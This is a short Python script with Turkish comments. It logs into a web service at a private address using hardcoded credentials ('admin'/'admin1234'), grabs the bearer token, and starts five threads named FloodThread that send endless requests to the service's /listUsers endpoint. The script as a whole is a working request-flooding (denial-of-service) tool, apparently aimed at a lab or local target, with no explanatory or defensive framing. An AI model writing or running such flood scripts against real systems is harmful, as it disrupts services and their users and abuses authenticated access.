import threading
import requests

login_url = "http://192.168.0.14/login"
payload = {
    "email": "admin",
    "password": "admin1234"
}

response = requests.post(login_url, json=payload)
if response.status_code == 200:
    try:
        response_data = response.json()
        token = response_data['token']
        print(f"Token: {token}")
    except Exception as e:
        print(f"[!] JSON ayrıştırma hatası: {e}")
        exit(1)
else:
    print(f"[!] Login başarısız: {response.status_code} - {response.text}")
    exit(1)

url = "http://192.168.0.14/listUsers"

headers = {
    "Authorization": f"Bearer {token}"
}

def flood():
    while True:
        try:
            response = requests.get(url, headers=headers)
            print(f"[{threading.current_thread().name}] Status: {response.status_code}")
        except Exception as e:
            print(f"[{threading.current_thread().name}] Hata: {e}")

# 5 thread başlat
for i in range(5):
    t = threading.Thread(target=flood, name=f"FloodThread-{i+1}")
    t.start()
